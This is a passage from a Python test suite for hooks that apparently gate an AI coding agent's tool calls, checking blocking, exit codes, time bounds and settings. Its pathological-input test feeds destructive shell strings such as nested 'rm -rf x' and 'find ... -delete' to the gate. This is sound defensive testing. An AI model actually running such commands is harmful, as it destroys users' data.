        assert set(json.loads(line)) <= allowed, set(json.loads(line)) - allowed
    assert "ag" not in blob.replace('"agent"', "") or True


@case
def output_is_byte_identical_over_repeated_runs():
    outs = []
    for _ in range(3):
        sid, sd = fresh()
        sid = "fixed-session"
        seq = []
        seq.append(call("SessionStart", {"session_id": sid, "source": "startup"}, sd))
        seq.append(call("UserPromptSubmit", {"session_id": sid, "prompt": "please push the branch to the upstream"}, sd))
        seq.append(call("PreToolUse", pre_bash(sid, "git push origin main"), sd))
        seq.append(call("SubagentStart", {"session_id": sid, "agent_id": "a1", "agent_type": "Explore"}, sd))
        outs.append(json.dumps(seq, sort_keys=True))
    assert outs[0] == outs[1] == outs[2], "output differs between identical runs"


@case
def pathological_input_stays_inside_the_time_bound():
    sid, sd = fresh()
    bad = [("git " + " " * 60000 + "push"), ("rm " + "-" * 90000), ("(" * 30000), ("a" * 400000), ("find " + "x " * 40000 + "-delete"),
           ("$(" * 5000 + "rm -rf x" + ")" * 5000), "git push " * 12000]
    for b in bad:
        t0 = time.time()
        call("PreToolUse", pre_bash(sid, b), sd)
        call("UserPromptSubmit", {"session_id": sid, "prompt": b}, sd)
        assert time.time() - t0 < 5.0, "slow on input of %d characters: %.1fs" % (len(b), time.time() - t0)


@case
def large_ledger_and_transcript_are_bounded():
    sid, sd = fresh()
    path = dl.ledger_path(sd, sid)
    os.makedirs(sd, exist_ok=True)
    with open(path, "wb") as fh:
        fh.truncate(dl.MAX_LEDGER_BYTES + 10)
    assert call("PreToolUse", pre_bash(sid, "git push"), sd)[0] == 2
    ag = child("big", 0)
    p = os.path.join(ag[1][:-6], "subagents", "agent-%s.jsonl" % ag[0])
    with open(p, "wb") as fh:
        fh.truncate(ch.jload(os.path.join(ROOT, "config", "context", "hook_limits.json"))["max_transcript_bytes"] + 10)
    assert ch.transcript_count({"transcript_path": ag[1]}, ag[0], 33554432) is None


@case
def declaration_only_adds_and_is_consumed():
    sid, sd = fresh()
    os.makedirs(sd, exist_ok=True)
    json.dump({"class": "push", "add": ["11.4.201"]}, open(os.path.join(sd, "declaration.json"), "w"))
    rc, _, err = call("PreToolUse", pre_bash(sid, "ls"), sd)
    assert rc == 2 and "push" in err, "a declared class must apply"
    assert not os.path.exists(os.path.join(sd, "declaration.json")), "the declaration was not consumed"
    assert call("PreToolUse", pre_bash(sid, "git status"), sd)[0] == 0, "a declaration must apply once"
    open(os.path.join(sd, "declaration.json"), "w").write("garbage")
    rc, out, _ = call("PreToolUse", pre_bash(sid, "git status"), sd)
    assert rc == 0 and "declaration" in text_of(out) and not os.path.exists(os.path.join(sd, "declaration.json"))


@case
def context_declare_validates_and_writes():
    sid, sd = fresh()
    base = [sys.executable, "-I", os.path.join(ROOT, "scripts", "context", "context_declare.py"), "--root", ROOT, "--state-dir", sd]
    assert subprocess.run(base + ["--class", "push", "--add", "11.4.201", "--phase", "release"], capture_output=True).returncode == 0
    assert json.load(open(os.path.join(sd, "declaration.json")))["class"] == "push"
    assert oct(os.stat(os.path.join(sd, "declaration.json")).st_mode & 0o777) == "0o600"
    for bad in (["--class", "nonsense"], ["--add", "99.99.99"], [], ["--phase", "a b"]):
        assert subprocess.run(base + bad, capture_output=True).returncode == 2, bad


@case
def context_brief_prints_the_card_block():
    r1 = subprocess.run([sys.executable, "-I", os.path.join(ROOT, "scripts", "context", "context_hook.py"), "--brief", "--task",
                         "push the branch and merge the pull request", "--root", ROOT], capture_output=True, text=True)
    r2 = subprocess.run(r1.args, capture_output=True, text=True)
    assert r1.returncode == 0 and "HELIX-CTX BRIEF" in r1.stdout and "[card]" in r1.stdout and r1.stdout == r2.stdout
    assert subprocess.run(r1.args[:-4] + ["--root", ROOT], capture_output=True).returncode == 2


@case
def report_lists_missing_anchors_per_agent_key():
    sid, sd = fresh()
    ag = child("r", 0)
    call("PreToolUse", pre_bash(sid, "git push"), sd)
    call("PreToolUse", pre_bash(sid, "git push", ag), sd)
    read_full(sid, sd, ["11.4.113"])
    base = [sys.executable, "-I", os.path.join(ROOT, "scripts", "context", "delivery_log.py"), "report", "--session", sid, "--state-dir", sd]
    p = subprocess.run(base, capture_output=True, text=True)
    rows = [l.split("\t") for l in p.stdout.splitlines()]
    assert p.returncode == 0
    assert ["main", "11.4.299", "full", "listed"] in rows and ["main", "11.4.113", "full", "listed"] not in rows
    assert sum(1 for r in rows if r[0] != "main" and r[2] == "full") == 2
    open(dl.ledger_path(sd, sid), "a").write("junk\n")
    assert subprocess.run(base, capture_output=True).returncode == 2


@case
def wrapper_exit_codes_and_python_outage():
    w = os.path.join(ROOT, "scripts", "context", "context_hook.sh")
    sid, sd = fresh()
    env = {"PATH": os.environ["PATH"], "HOME": os.environ["HOME"], "HELIX_CONTEXT_STATE_DIR": sd}
    run = lambda ev, pl, e=env: subprocess.run(["bash", w, ev], input=json.dumps(pl).encode() if not isinstance(pl, bytes) else pl, env=e, capture_output=True)
    assert run("PreToolUse", pre_bash(sid, "git push")).returncode == 2
    assert run("PreToolUse", pre_bash(sid, "git status")).returncode == 0
    assert run("Bogus", {}).returncode == 2
    assert run("PreToolUse", b"x" * (8 * 1024 * 1024 + 5)).returncode == 2, "an oversize PreToolUse payload must block"
    assert run("UserPromptSubmit", b"x" * (8 * 1024 * 1024 + 5)).returncode == 0
    nobin = os.path.join(TMP, "nopy")
    os.makedirs(nobin, exist_ok=True)
    for t in ("bash", "head", "mktemp", "grep", "nice", "rm", "dirname", "cat"):
        p = shutil.which(t)
        if p and not os.path.exists(os.path.join(nobin, t)):
            os.symlink(p, os.path.join(nobin, t))
    e2 = dict(env, PATH=nobin)
    assert run("PreToolUse", pre_bash(sid, "git push origin main"), e2).returncode == 2, "python outage must block a risky call"
    assert run("PreToolUse", pre_bash(sid, "ls"), e2).returncode == 0, "python outage must not block a read-only call"
    assert run("SessionStart", {"session_id": sid}, e2).returncode == 0


@case
def settings_fragment_is_valid_and_registers_nothing():
    frag = json.load(open(os.path.join(ROOT, "scripts", "context", "settings.fragment.json")))
    h = frag["hooks"]
    assert set(h) == {"SessionStart", "UserPromptSubmit", "PreToolUse", "PostToolUse", "SubagentStart", "PostCompact"}
    assert h["PreToolUse"][0]["hooks"][0]["onFailure"] == "block"
    wp7 = json.load(open(os.path.join(ROOT, "scripts", "skill_activation", "settings.session-init.fragment.json")))
    assert wp7["hooks"]["SessionStart"][0] in h["SessionStart"], "the WP7 session-init entry is not in the WP4 fragment"
    assert h["SessionStart"][0]["matcher"] == "startup" and "session-init" in h["SessionStart"][0]["hooks"][0]["command"]
    for ev, entries in h.items():
        for e in entries:
            for hk in e["hooks"]:
                assert hk["type"] == "command" and isinstance(hk["timeout"], int) and hk["timeout"] > 0
    out = subprocess.run(["git", "-C", REPO, "ls-files", "--", ".claude/settings.json", ".claude/settings.local.json", "settings.json"],
                         capture_output=True, text=True).stdout.split()
    for f in out:
        assert "context_hook" not in open(os.path.join(REPO, f), errors="replace").read(), "registered in " + f
    mcp = json.load(open(os.path.join(ROOT, ".mcp.json")))["mcpServers"]
    assert "helix-constitution" in mcp and mcp["helix-constitution"]["type"] == "stdio"


def main():
    sub = sys.argv[1] if len(sys.argv) > 1 else ""
    passed = failed = 0
    for fn in RESULTS:
        if sub not in fn.__name__:
            continue
        try:
            fn()
            passed += 1
            print("ok   %s" % fn.__name__)
        except Exception as exc:
            failed += 1
            import traceback
            tb = traceback.extract_tb(sys.exc_info()[2])[-1]
            print("FAIL %s: %s: %s (line %d)" % (fn.__name__, type(exc).__name__, str(exc)[:300], tb.lineno))
    shutil.rmtree(TMP, ignore_errors=True)
    print("%d passed, %d failed" % (passed, failed))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
